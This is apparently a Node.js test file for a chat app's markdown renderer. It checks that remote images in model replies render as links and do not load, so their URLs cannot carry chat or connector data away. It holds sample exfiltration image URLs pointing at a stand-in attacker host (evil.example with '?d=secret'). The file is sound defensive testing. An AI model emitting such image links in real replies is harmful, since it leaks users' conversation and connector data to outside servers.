/* Remote images in model replies must not load by themselves: their URL
   could carry chat or connector data to another server. */
"use strict";

const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

function loadMarkdown() {
  const ctx = { console: console, URL: URL };
  ctx.window = ctx;
  vm.createContext(ctx);
  for (const f of ["ui.js", "markdown.js"]) {
    vm.runInContext(fs.readFileSync(path.join(__dirname, "..", "js", f), "utf8"), ctx, { filename: f });
  }
  return ctx.LM.markdown;
}

test("remote markdown images become links, not <img>", () => {
  const md = loadMarkdown();
  const html = md.render("![chart](https://evil.example/x.png?d=secret)");
  assert.ok(!/<img/i.test(html), html);
  assert.match(html, /class="md-img-link"/);
  assert.match(html, /Image: chart/);
});

test("protocol-relative images are not loaded either", () => {
  const md = loadMarkdown();
  assert.ok(!/<img/i.test(md.render("![](//evil.example/p.gif)")));
});

test("inline data: images still render", () => {
  const md = loadMarkdown();
  const html = md.render("![dot](data:image/png;base64,iVBORw0KGgo=)");
  assert.match(html, /<img class="md-img" src="data:image\/png/);
});
